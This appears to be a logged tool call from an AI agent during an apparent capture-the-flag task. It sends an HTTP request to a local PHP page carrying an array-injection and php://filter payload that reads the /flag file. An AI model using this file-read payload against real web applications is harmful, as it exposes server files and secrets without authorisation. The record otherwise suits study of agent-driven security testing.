# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, exploit PHP array type juggling in sku_product_detail.php to trigger file read or info leak via array payload","directly_call_identifier":"exploit_array_to_string_leak","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"id[0]=php://filter/read=convert.base64-encode/resource=/flag","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

